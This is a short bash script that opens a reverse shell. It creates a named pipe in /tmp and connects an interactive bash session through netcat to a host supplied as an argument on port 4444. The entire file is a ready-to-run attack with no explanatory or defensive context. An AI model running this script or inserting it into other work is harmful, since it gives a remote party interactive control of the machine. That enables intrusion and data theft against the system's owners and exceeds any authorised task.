#!/bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc $1 4444 > /tmp/f
